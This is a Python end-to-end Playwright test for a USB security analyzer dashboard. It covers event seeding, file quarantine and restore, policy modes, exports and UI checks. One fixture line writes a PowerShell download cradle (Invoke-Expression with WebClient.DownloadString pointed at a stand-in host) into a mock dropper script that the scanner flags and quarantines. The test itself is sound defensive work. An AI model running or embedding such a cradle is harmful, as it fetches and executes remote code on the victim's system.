"""End-to-end headless Chromium Playwright verification against a live isolated uvicorn server."""

from __future__ import annotations

import hashlib
import json
import os
import re
import socket
import sqlite3
import subprocess
import sys
import time
from collections.abc import Iterator
from contextlib import closing
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from uuid import uuid4

import httpx
import psutil
import pytest
from playwright.sync_api import Download, Page, expect, sync_playwright
from playwright.sync_api import Error as PlaywrightError

from usb_analyzer.core.config import get_repo_root
from usb_analyzer.core.database import EventStore
from usb_analyzer.core.migrations import GENESIS_HASH, compute_record_hash
from usb_analyzer.service import ensure_api_token

CODE_DIR = Path(__file__).resolve().parent.parent
DIST_INDEX = CODE_DIR / "usb_analyzer" / "api" / "static" / "dist" / "index.html"
MOCK_USB_DEVICE_ID = r"USBSTOR\DISK&VEN_E2E&PROD_FLASH\E2E_TEST_001"


def _find_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def _seed_synthetic_events(db_path: Path, count: int) -> None:
    """Seed ``count`` valid hash-chained synthetic events into an isolated SQLite DB."""
    EventStore(db_path)
    base_time = datetime.now(UTC) - timedelta(hours=2)
    prev_hash = GENESIS_HASH
    rows: list[tuple[str, str, str, str, str, str, str, str | None, str, str, str]] = []

    for idx in range(count):
        event_id = str(uuid4())
        ts = (base_time + timedelta(seconds=idx * 4)).isoformat()
        device_id = rf"USB\VID_0951&PID_1666\E2E_FLASH_{idx % 8:02d}"
        source = "device-monitor" if idx % 2 == 0 else "policy-engine"
        severity = "warning" if idx % 25 == 0 else ("critical" if idx % 100 == 0 else "info")
        event_type = "policy.violation" if severity == "warning" else ("device.blocked" if severity == "critical" else "device.connected")
        details_json = json.dumps(
            {
                "name": f"Kingston DataTraveler #{idx % 8:02d}",
                "vendor_id": "0951",
                "product_id": "1666",
                "serial_number": f"E2E_FLASH_{idx % 8:02d}",
                "device_type": "USB Storage Drive",
                "reason": "Synthetic E2E event telemetry record",
                "suppress_toast": True,
            },
            sort_keys=True,
        )
        rec_hash = compute_record_hash(
            prev_hash=prev_hash,
            event_id=event_id,
            time_iso=ts,
            device_id=device_id,
            source=source,
            severity=severity,
            event_type=event_type,
            details_json=details_json,
            scan_id=None,
            app_version="0.2.0",
        )
        rows.append((
            event_id,
            ts,
            device_id,
            source,
            severity,
            event_type,
            details_json,
            None,
            "0.2.0",
            prev_hash,
            rec_hash,
        ))
        prev_hash = rec_hash

    with closing(sqlite3.connect(db_path, timeout=15.0)) as conn, conn:
        conn.executemany(
            """
            INSERT INTO events (
                id, time, device_id, source, severity, event_type, details,
                scan_id, app_version, prev_hash, record_hash
            )
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            rows,
        )


@pytest.fixture
def isolated_e2e_server(tmp_path: Path) -> Iterator[dict[str, Any]]:
    """Launch an ephemeral-port uvicorn server in an isolated temp runtime directory."""
    if not DIST_INDEX.is_file():
        pytest.fail(f"Built frontend dist missing at {DIST_INDEX}")

    repo_root = get_repo_root()
    real_dbs = [CODE_DIR / "data" / "usb_analyzer.db"]
    if repo_root is not None:
        real_dbs.append(repo_root / "data" / "usb_analyzer.db")
    real_db_state = {p: (p.stat().st_mtime_ns if p.exists() else None) for p in real_dbs}

    runtime_dir = tmp_path / "runtime"
    db_path = runtime_dir / "usb_analyzer.db"
    quarantine_dir = runtime_dir / "quarantine"
    log_dir = runtime_dir / "logs"
    spool_dir = runtime_dir / "spool"
    token_path = runtime_dir / ".api_token"
    mock_usb_root = tmp_path / "mock_usb_drive"
    hook_dir = tmp_path / "e2e_hook"

    for folder in (runtime_dir, quarantine_dir, log_dir, spool_dir, mock_usb_root, hook_dir):
        folder.mkdir(parents=True, exist_ok=True)

    token = ensure_api_token(token_path)
    port = _find_free_port()
    base_url = f"http://127.0.0.1:{port}"

    # Non-destructive E2E hook inside tmp_path isolates host USB hardware and provides a mock removable root
    (hook_dir / "sitecustomize.py").write_text(
        "\n".join([
            "import os",
            "from pathlib import Path",
            "_usb_root = os.environ.get('USB_ANALYZER_E2E_USB_ROOT', '').strip()",
            "if _usb_root:",
            "    from usb_analyzer.api import main as _api_main",
            "    _root_path = Path(_usb_root).resolve()",
            "    _dev_id = os.environ.get('USB_ANALYZER_E2E_USB_DEVICE_ID', 'USBSTOR\\\\DISK&VEN_E2E&PROD_FLASH\\\\E2E_TEST_001')",
            "    _api_main.get_connected_usb_devices = lambda _runtime=None: {}",
            "    _api_main.get_mounted_usb_volumes = lambda: [(_dev_id, _root_path)]",
        ]) + "\n",
        encoding="utf-8",
    )

    env = os.environ.copy()
    existing_pp = env.get("PYTHONPATH", "").strip()
    pp_parts = [str(hook_dir), str(CODE_DIR)]
    if existing_pp:
        pp_parts.append(existing_pp)
    env["PYTHONPATH"] = os.pathsep.join(pp_parts)
    env["USB_ANALYZER_DATA_DIR"] = str(runtime_dir)
    env["USB_ANALYZER_DATABASE_PATH"] = str(db_path)
    env["USB_ANALYZER_QUARANTINE_DIR"] = str(quarantine_dir)
    env["USB_ANALYZER_LOG_DIR"] = str(log_dir)
    env["USB_ANALYZER_SPOOL_DIR"] = str(spool_dir)
    env["USB_ANALYZER_AUTH_TOKEN_PATH"] = str(token_path)
    env["USB_ANALYZER_API_HOST"] = "127.0.0.1"
    env["USB_ANALYZER_API_PORT"] = str(port)
    env["USB_ANALYZER_API_BASE_URL"] = base_url
    env["USB_ANALYZER_DISABLE_NOTIFICATIONS"] = "1"
    env["USB_ANALYZER_E2E_USB_ROOT"] = str(mock_usb_root)
    env["USB_ANALYZER_E2E_USB_DEVICE_ID"] = MOCK_USB_DEVICE_ID
    # Explicit, test-only safety switches (product code has no implicit pytest detection):
    # dry-run guarantees the server can never disable a real keyboard/mouse/USB port.
    env["USB_ANALYZER_ENFORCEMENT_DRY_RUN"] = "1"
    env.pop("USB_ANALYZER_ALLOW_DEV_ORIGINS", None)
    env.pop("USB_ANALYZER_ALLOW_TESTSERVER_ORIGIN", None)
    # Never inherit a developer .env pointing elsewhere: every path is pinned to tmp_path above.
    for key in ("USB_ANALYZER_DATA_DIR", "USB_ANALYZER_DATABASE_PATH", "USB_ANALYZER_QUARANTINE_DIR",
                "USB_ANALYZER_LOG_DIR", "USB_ANALYZER_SPOOL_DIR", "USB_ANALYZER_AUTH_TOKEN_PATH"):
        assert Path(env[key]).resolve().is_relative_to(tmp_path.resolve()), f"{key} escapes tmp_path"

    uvicorn_log = log_dir / "uvicorn_e2e.log"
    with open(uvicorn_log, "wb") as log_handle:
        proc = subprocess.Popen(  # noqa: S603 - fixed local uvicorn command with sys.executable
            [
                sys.executable,
                "-m",
                "uvicorn",
                "usb_analyzer.api.main:app",
                "--host",
                "127.0.0.1",
                "--port",
                str(port),
                "--log-level",
                "warning",
            ],
            cwd=str(CODE_DIR),
            env=env,
            stdin=subprocess.DEVNULL,
            stdout=log_handle,
            stderr=subprocess.STDOUT,
        )

    try:
        ready = False
        deadline = time.monotonic() + 20.0
        while time.monotonic() < deadline:
            if proc.poll() is not None:
                log_txt = uvicorn_log.read_text(encoding="utf-8", errors="replace")
                raise RuntimeError(f"uvicorn exited prematurely (code {proc.returncode}):\n{log_txt}")
            try:
                resp = httpx.get(f"{base_url}/api/v1/health", timeout=1.0)
                if resp.status_code == 200:
                    ready = True
                    break
            except httpx.HTTPError:
                time.sleep(0.15)

        if not ready:
            log_txt = uvicorn_log.read_text(encoding="utf-8", errors="replace")
            raise RuntimeError(f"uvicorn failed to become healthy on {base_url}:\n{log_txt}")

        yield {
            "base_url": base_url,
            "port": port,
            "db_path": db_path,
            "quarantine_dir": quarantine_dir,
            "mock_usb_root": mock_usb_root,
            "token": token,
            "pid": proc.pid,
        }
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=5.0)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=5.0)
        assert proc.poll() is not None
        assert not psutil.pid_exists(proc.pid)

        for real_db, mtime in real_db_state.items():
            if mtime is not None:
                assert real_db.stat().st_mtime_ns == mtime, f"E2E modified real database {real_db}"
            else:
                assert not real_db.exists(), f"E2E created real database {real_db}"


def _launch_chromium(pw: Any) -> Any:
    """Launch headless Chromium, or skip explicitly when the browser binary is not installed.

    Set USB_ANALYZER_E2E_REQUIRE_BROWSER=1 (CI does) to turn a missing browser into a failure.
    Set USB_ANALYZER_E2E_CHROMIUM_EXECUTABLE to use an already-installed Chromium build.
    """
    kwargs: dict[str, Any] = {"headless": True}
    exe = os.environ.get("USB_ANALYZER_E2E_CHROMIUM_EXECUTABLE", "").strip()
    if exe:
        kwargs["executable_path"] = exe
    try:
        return pw.chromium.launch(**kwargs)
    except PlaywrightError as exc:
        if "Executable doesn't exist" not in str(exc):
            raise
        if os.environ.get("USB_ANALYZER_E2E_REQUIRE_BROWSER") == "1":
            raise
        pytest.skip(
            "Playwright Chromium build required by the installed playwright package is not installed "
            "(run `playwright install chromium`); E2E browser test NOT executed."
        )


def _open_dashboard_with_ticket(page: Page, base_url: str, token: str) -> None:
    """Open the dashboard the way launchers do: one-time launch ticket in the URL fragment."""
    with httpx.Client(base_url=base_url, timeout=10.0) as api_http:
        unauth = api_http.post("/api/v1/auth/launch-ticket")
        assert unauth.status_code in (401, 403), "launch ticket must require the API token"
        resp = api_http.post("/api/v1/auth/launch-ticket", headers={"X-API-Token": token})
        assert resp.status_code == 200, resp.text
        body = resp.json()
    assert body["dashboard_url"].startswith(f"{base_url}/#launch=")
    page.goto(body["dashboard_url"], wait_until="networkidle")


def _expect_download(page: Page, trigger: Any) -> tuple[str, bytes]:
    with page.expect_download(timeout=10000) as dl_info:
        trigger()
    dl: Download = dl_info.value
    dl_path = dl.path()
    assert dl_path is not None
    content = Path(dl_path).read_bytes()
    return dl.suggested_filename, content


def test_e2e_browser_full_workflow(isolated_e2e_server: dict[str, Any]) -> None:
    base_url: str = isolated_e2e_server["base_url"]
    db_path: Path = isolated_e2e_server["db_path"]
    mock_usb_root: Path = isolated_e2e_server["mock_usb_root"]
    quarantine_dir: Path = isolated_e2e_server["quarantine_dir"]
    token: str = isolated_e2e_server["token"]
    auth_headers = {"X-API-Token": token}

    external_requests: list[str] = []
    console_errors: list[str] = []
    page_errors: list[str] = []
    server_5xx: list[tuple[int, str]] = []
    http_4xx: list[tuple[int, str]] = []

    with sync_playwright() as pw:
        browser = _launch_chromium(pw)
        context = browser.new_context(
            viewport={"width": 1440, "height": 900},
            accept_downloads=True,
        )
        page = context.new_page()

        def _on_request(req: Any) -> None:
            url = str(req.url)
            if url.startswith(("http://", "https://")) and not url.startswith(base_url):
                external_requests.append(url)

        def _on_response(resp: Any) -> None:
            if resp.status >= 500:
                server_5xx.append((resp.status, str(resp.url)))
            elif resp.status >= 400:
                http_4xx.append((resp.status, str(resp.url)))

        page.on("request", _on_request)
        page.on("response", _on_response)
        page.on("console", lambda msg: console_errors.append(msg.text) if msg.type == "error" else None)
        page.on("pageerror", lambda err: page_errors.append(str(err)))

        try:
            # 1. Initial boot: Bento palette, local Montserrat font, Live WebSocket, zero external requests/errors
            _open_dashboard_with_ticket(page, base_url, token)
            expect(page.locator("#api-status")).to_have_text("Live WebSocket", timeout=10000)
            expect(page.locator("#total-events")).to_have_text("0")

            theme_check = page.evaluate(
                """async () => {
                    await document.fonts.ready;
                    const loadedFonts = [...document.fonts].map((f) => ({ family: f.family, status: f.status }));
                    const rootStyle = getComputedStyle(document.documentElement);
                    const bodyBg = getComputedStyle(document.body).backgroundColor;
                    const bodyFont = getComputedStyle(document.body).fontFamily;
                    const navActiveBg = getComputedStyle(document.getElementById("nav-dashboard")).backgroundColor;
                    const accentBg = getComputedStyle(document.getElementById("scan-storage-btn")).backgroundColor;
                    return {
                        loadedFonts,
                        lodenVar: rootStyle.getPropertyValue("--loden-900").trim().toLowerCase(),
                        creamVar: rootStyle.getPropertyValue("--bg-app").trim().toLowerCase(),
                        redVar: rootStyle.getPropertyValue("--pachino-red").trim().toLowerCase(),
                        bodyBg,
                        bodyFont,
                        navActiveBg,
                        accentBg,
                    };
                }"""
            )
            assert theme_check["lodenVar"] == "#1d422e"
            assert theme_check["creamVar"] == "#e8e0d2"
            assert theme_check["redVar"] == "#f0422a"
            assert theme_check["bodyBg"] == "rgb(232, 224, 210)"
            assert theme_check["navActiveBg"] == "rgb(29, 66, 46)"
            assert theme_check["accentBg"] == "rgb(240, 66, 42)"
            assert "Montserrat" in theme_check["bodyFont"]
            assert any(
                "Montserrat" in f["family"] and f["status"] == "loaded"
                for f in theme_check["loadedFonts"]
            )

            # 2. Seed 1,249 DB events + 1 scan.completed event (with scan errors & real file) via authenticated API = 1,250 total
            payload_file = mock_usb_root / "dropper_payload.ps1"
            payload_bytes = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://invalid.local/p')"
            payload_file.write_bytes(payload_bytes)
            sha256_hex = hashlib.sha256(payload_bytes).hexdigest()
            md5_hex = hashlib.md5(payload_bytes, usedforsecurity=False).hexdigest()

            _seed_synthetic_events(db_path, 1249)

            with httpx.Client(base_url=base_url, timeout=10.0) as api_http:
                scan_ev_resp = api_http.post(
                    "/api/v1/events",
                    headers=auth_headers,
                    json={
                        "device_id": MOCK_USB_DEVICE_ID,
                        "source": "storage-scanner",
                        "severity": "warning",
                        "event_type": "scan.completed",
                        "details": {
                            "scan_id": "e2e-scan-err-001",
                            "name": "E2E Removable Flash",
                            "volume_path": str(mock_usb_root),
                            "files_scanned": 1,
                            "flagged_count": 1,
                            "max_risk_score": 85,
                            "volume_risk_level": "critical",
                            "rule_set_version": "yara-x-0.2.0",
                            "suppress_toast": True,
                            "errors": [
                                {
                                    "path": "locked_sys\\unreadable.bin",
                                    "error": "PermissionError: Access denied",
                                }
                            ],
                            "file_analyses": [
                                {
                                    "id": "e2e-file-001",
                                    "scan_id": "e2e-scan-err-001",
                                    "device_id": MOCK_USB_DEVICE_ID,
                                    "path": "dropper_payload.ps1",
                                    "size": len(payload_bytes),
                                    "sha256": sha256_hex,
                                    "md5": md5_hex,
                                    "file_type": "PowerShell Script",
                                    "entropy": 5.42,
                                    "risk_score": 85,
                                    "risk_level": "critical",
                                    "classification": "high_suspicious",
                                    "confidence": "high",
                                    "flags": ["risky_extension", "yara:PowerShell_Download_Cradle"],
                                    "risk_factors": [
                                        {
                                            "indicator": "yara:PowerShell_Download_Cradle",
                                            "category": "yara",
                                            "detail": "Matched PowerShell download cradle",
                                            "points": 60,
                                        }
                                    ],
                                    "metadata": {"extension": ".ps1", "extension_mismatch": False},
                                    "yara_matches": [
                                        {"rule": "PowerShell_Download_Cradle", "namespace": "usb_malware"}
                                    ],
                                    "change_status": "new",
                                }
                            ],
                        },
                    },
                )
                assert scan_ev_resp.status_code == 201

            page.reload(wait_until="networkidle")
            expect(page.locator("#api-status")).to_have_text("Live WebSocket", timeout=10000)
            expect(page.locator("#total-events")).to_have_text("1250", timeout=10000)

            # Switch to Event Log tab and verify pagination + X-Total-Count + search
            with page.expect_response(lambda r: "/api/v1/events?" in r.url and r.status == 200) as ev_resp_info:
                page.get_by_role("tab", name="Event Log").click()
            ev_resp = ev_resp_info.value
            assert ev_resp.headers.get("x-total-count") == "1250"

            expect(page.locator(".table-subbar-right")).to_contain_text("Showing 50 of 1250 events")
            expect(page.locator(".pagination-info")).to_contain_text("Page 1 of 25")

            page.get_by_role("button", name="Next").click()
            expect(page.locator(".pagination-info")).to_contain_text("Page 2 of 25")

            # Search filter verification
            page.locator("#search-input").fill("dropper_payload.ps1")
            expect(page.locator(".table-subbar-right")).to_contain_text("Showing 1 of 1 event")
            page.locator("#search-input").fill("")
            expect(page.locator(".table-subbar-right")).to_contain_text("of 1250 events")

            # 3a. Trigger File Forensic Inspection modal on scan.completed event containing errors
            page.get_by_role("tab", name="Files").click()
            expect(page.locator(".inline-warning-banner")).to_contain_text("Scan Errors / Skipped Paths (1)")
            file_row = page.locator("#file-analysis-table-body tr", has_text="dropper_payload.ps1")
            expect(file_row).to_be_visible()
            file_row.get_by_role("button", name="Inspect").click()

            modal = page.locator("dialog[open]")
            expect(modal).to_be_visible()
            expect(modal.locator(".modal-title")).to_have_text("File Forensic Inspection")
            expect(modal.locator(".inline-warning-banner")).to_contain_text("Scan Errors Reported on Volume (1)")
            expect(modal.locator(".inline-warning-banner")).to_contain_text("PermissionError: Access denied")

            # Isolate directly from modal -> reversible Quarantine Vault
            modal.get_by_role("button", name="Isolate to Quarantine").click()
            expect(modal).to_be_hidden()
            assert not payload_file.exists()

            # 3b. Open Quarantine Vault tab -> verify SHA-256 + Restore + Delete confirmation dialogs
            page.get_by_role("tab", name=re.compile(r"Quarantine Vault")).click()
            quar_panel = page.locator('[aria-label="Quarantine vault artifacts"]')
            quar_row = quar_panel.locator("tbody tr", has_text="dropper_payload.ps1").first
            expect(quar_row).to_contain_text("QUARANTINED")
            expect(quar_row).to_contain_text(sha256_hex[:20])

            quar_row.get_by_role("button", name="Restore").click()
            restore_dialog = page.locator("dialog[open]")
            expect(restore_dialog.locator(".modal-title")).to_have_text("Restore Quarantined Artifact?")
            expect(restore_dialog).to_contain_text(sha256_hex)
            restore_dialog.get_by_role("button", name="Verify SHA-256 & Restore").click()
            expect(restore_dialog).to_be_hidden()

            expect(quar_panel.locator("tbody tr", has_text="RESTORED").first).to_be_visible()
            assert payload_file.is_file()
            assert payload_file.read_bytes() == payload_bytes

            # Re-isolate via API so we test permanent Delete confirmation dialog cleanly
            with httpx.Client(base_url=base_url, timeout=10.0) as api_http:
                iso_resp = api_http.post(
                    "/api/v1/quarantine",
                    headers=auth_headers,
                    json={
                        "source_path": str(payload_file),
                        "device_id": MOCK_USB_DEVICE_ID,
                        "reason": "E2E delete verification",
                        "classification": "high_suspicious",
                        "confidence": "high",
                    },
                )
                assert iso_resp.status_code == 201
                vault_path_2 = Path(iso_resp.json()["quarantine_path"])
                assert vault_path_2.parent.resolve() == quarantine_dir.resolve()

            page.locator("#refresh-btn").click()
            quar_active_row = quar_panel.locator("tbody tr", has_text="QUARANTINED").first
            expect(quar_active_row).to_be_visible(timeout=10000)
            quar_active_row.get_by_role("button", name="Delete").click()

            delete_dialog = page.locator("dialog[open]")
            expect(delete_dialog.locator(".modal-title")).to_have_text("Delete Quarantined Artifact?")
            expect(delete_dialog).to_contain_text(sha256_hex)
            delete_dialog.get_by_role("button", name="Permanently Delete").click()
            expect(delete_dialog).to_be_hidden()

            expect(quar_panel.locator("tbody tr", has_text="DELETED").first).to_be_visible()
            assert not vault_path_2.exists()

            # 3c. Policy Mode switcher (enforce -> balanced -> audit_only) & honest MITRE matrix
            with httpx.Client(base_url=base_url, timeout=10.0) as api_http:
                page.locator("#policy-menu-wrap-btn").click()
                page.get_by_role("menuitemradio", name=re.compile(r"Balanced Mode")).click()
                expect(page.locator("#policy-menu-label")).to_have_text("Balanced")
                assert api_http.get("/api/v1/policy/status", headers=auth_headers).json()["mode"] == "balanced"

                page.locator("#policy-menu-wrap-btn").click()
                page.get_by_role("menuitemradio", name=re.compile(r"Audit Only")).click()
                expect(page.locator("#policy-menu-label")).to_have_text("Audit Only")
                assert api_http.get("/api/v1/policy/status", headers=auth_headers).json()["mode"] == "audit_only"

            page.locator("#nav-mitre").click()
            mitre_dialog = page.locator("dialog[open]")
            expect(mitre_dialog.locator(".modal-title")).to_have_text("Threat Matrix")
            expect(mitre_dialog).to_contain_text("Audit Only Mode")
            status_badges = [
                b.strip().lower()
                for b in mitre_dialog.locator("td.col-align-right .badge-status").all_inner_texts()
            ]
            assert status_badges
            assert all("enforced" not in badge for badge in status_badges)
            summary_strip_text = mitre_dialog.locator(".mitre-summary-strip").inner_text()
            assert "Audit Only Mode" in summary_strip_text
            assert "Enforced" not in summary_strip_text
            t1052_row = mitre_dialog.locator("tbody tr", has_text="T1052.001")
            expect(t1052_row).to_contain_text("Partial")
            t1091_row = mitre_dialog.locator("tbody tr", has_text="T1091")
            expect(t1091_row).to_contain_text("Partial")
            mitre_dialog.get_by_role("button", name="Close Matrix").click()
            expect(mitre_dialog).to_be_hidden()

            # 3d. Settings dialog updates policy mode, sound preference, and Light/Dark/System theme
            page.locator("#nav-security-settings").click()
            settings_dialog = page.locator("dialog[open]")
            # Settings embeds a closed nested confirm <dialog>; its title is in the DOM, so take the first (outer) heading.
            expect(settings_dialog.locator(".modal-title").first).to_have_text("Settings")
            expect(settings_dialog).to_contain_text("Port Enforcement")
            settings_dialog.locator("#theme-opt-dark").click()
            assert page.evaluate("() => document.documentElement.dataset.theme") == "dark"
            settings_dialog.locator("#theme-opt-light").click()
            assert page.evaluate("() => document.documentElement.dataset.theme") == "light"
            settings_dialog.locator("#theme-opt-system").click()
            assert page.evaluate("() => document.documentElement.getAttribute('data-theme')") is None
            settings_dialog.locator("#settings-policy-menu-wrap-btn").click()
            settings_dialog.get_by_role("menuitemradio", name=re.compile(r"Enforce \(Active Blocking")).click()
            settings_dialog.locator("#setting-sound-alerts").uncheck()
            settings_dialog.locator("#save-settings-btn").click()
            expect(settings_dialog).to_be_hidden()
            expect(page.locator("#policy-menu-label")).to_have_text("Enforce")

            # 3e. Export reports (CSV, JSON, PDF) before clearing events
            page.locator("#export-menu-wrap-btn").click()
            csv_name, csv_bytes = _expect_download(
                page,
                lambda: page.get_by_role("menuitem", name=re.compile(r"CSV Export")).click(),
            )
            assert csv_name.endswith(".csv")
            csv_text = csv_bytes.decode("utf-8-sig")
            assert "Event ID,Record Type,Timestamp (UTC)" in csv_text

            page.locator("#export-menu-wrap-btn").click()
            json_name, json_bytes = _expect_download(
                page,
                lambda: page.get_by_role("menuitem", name=re.compile(r"JSON Export")).click(),
            )
            assert json_name.endswith(".json")
            parsed_json = json.loads(json_bytes.decode("utf-8"))
            assert isinstance(parsed_json, list)
            assert len(parsed_json) > 0

            page.locator("#export-menu-wrap-btn").click()
            pdf_name, pdf_bytes = _expect_download(
                page,
                lambda: page.get_by_role("menuitem", name=re.compile(r"PDF Report")).click(),
            )
            assert pdf_name.endswith(".pdf")
            assert pdf_bytes.startswith(b"%PDF-1.")

            # 3f. Clear Log destructive confirmation <dialog>: Cancel preserves rows, Confirm clears to 0
            before_clear_text = page.locator("#total-events").inner_text().strip()
            assert int(before_clear_text) >= 1250

            page.locator("#clear-log-btn").click()
            clear_dialog = page.locator("dialog[open]")
            expect(clear_dialog.locator(".modal-title")).to_have_text("Clear Hardware Telemetry Log?")
            clear_dialog.get_by_role("button", name="Cancel").click()
            expect(clear_dialog).to_be_hidden()
            expect(page.locator("#total-events")).to_have_text(before_clear_text)

            page.locator("#clear-log-btn").click()
            clear_dialog = page.locator("dialog[open]")
            with page.expect_response(
                lambda r: "/api/v1/events?confirm=true" in r.url and r.request.method == "DELETE"
            ) as del_resp_info:
                clear_dialog.get_by_role("button", name="Confirm Clear Log").click()
            assert del_resp_info.value.status == 200
            expect(clear_dialog).to_be_hidden()
            expect(page.locator("#total-events")).to_have_text("0", timeout=10000)
            expect(page.locator(".onboarding-card")).to_be_visible()

            # 3g. Live WebSocket broadcast (POST /api/v1/events) updates UI without page reload
            with httpx.Client(base_url=base_url, timeout=10.0) as api_http:
                ws_ev = api_http.post(
                    "/api/v1/events",
                    headers=auth_headers,
                    json={
                        "device_id": r"USB\VID_CAFE&PID_BABE\LIVE_WS_01",
                        "source": "device-monitor",
                        "severity": "info",
                        "event_type": "device.connected",
                        "details": {
                            "name": "Live WS Telemetry Probe",
                            "vendor_id": "CAFE",
                            "product_id": "BABE",
                            "serial_number": "LIVE_WS_01",
                            "suppress_toast": True,
                        },
                    },
                )
                assert ws_ev.status_code == 201

            expect(page.locator("#total-events")).to_have_text("1", timeout=10000)
            page.get_by_role("tab", name="Devices").click()
            expect(page.locator("#events-table")).to_contain_text("Live WS Telemetry Probe", timeout=10000)

            # 3h. Layout overflow, visible mobile posture badge & dark-mode contrast checks across viewports
            for width, height in ((1440, 900), (1024, 768), (768, 900), (390, 844)):
                page.set_viewport_size({"width": width, "height": height})
                page.emulate_media(color_scheme="dark")
                expect(page.locator(".topbar-posture-pill")).to_be_visible()
                assert page.evaluate("() => document.documentElement.scrollWidth <= window.innerWidth") is True
                page.wait_for_timeout(220)
                dark_styles = page.evaluate(
                    """() => {
                        const root = getComputedStyle(document.documentElement);
                        const topbar = getComputedStyle(document.querySelector('.topbar')).backgroundColor;
                        const search = getComputedStyle(document.querySelector('.search-wrapper')).backgroundColor;
                        const inspectBtn = document.querySelector('.btn-table-inspect');
                        const inspectBg = inspectBtn ? getComputedStyle(inspectBtn).backgroundColor : null;
                        return {
                            lodenTextVar: root.getPropertyValue('--loden-text').trim().toLowerCase(),
                            topbar,
                            search,
                            inspectBg,
                        };
                    }"""
                )
                assert dark_styles["lodenTextVar"] == "#8ad4ac"
                assert dark_styles["topbar"] == "rgb(19, 28, 23)"
                assert dark_styles["search"] == "rgb(31, 43, 36)"
                if dark_styles["inspectBg"] is not None:
                    assert dark_styles["inspectBg"] == "rgb(31, 43, 36)"
                page.locator("#sidebar-toggle-btn").click()
                assert page.evaluate("() => document.documentElement.scrollWidth <= window.innerWidth") is True
                if width <= 1024:
                    page.locator("#sidebar-close-btn").click()
                else:
                    page.locator("#sidebar-toggle-btn").click()
                page.emulate_media(color_scheme="light")

            assert external_requests == [], f"Unexpected external HTTP/S requests: {external_requests}"
            assert console_errors == [], f"Console errors observed: {console_errors}"
            assert page_errors == [], f"Uncaught page errors observed: {page_errors}"
            assert server_5xx == [], f"HTTP 5xx responses observed: {server_5xx}"
            assert http_4xx == [], f"Unexpected HTTP 4xx responses observed: {http_4xx}"
        finally:
            context.close()
            browser.close()
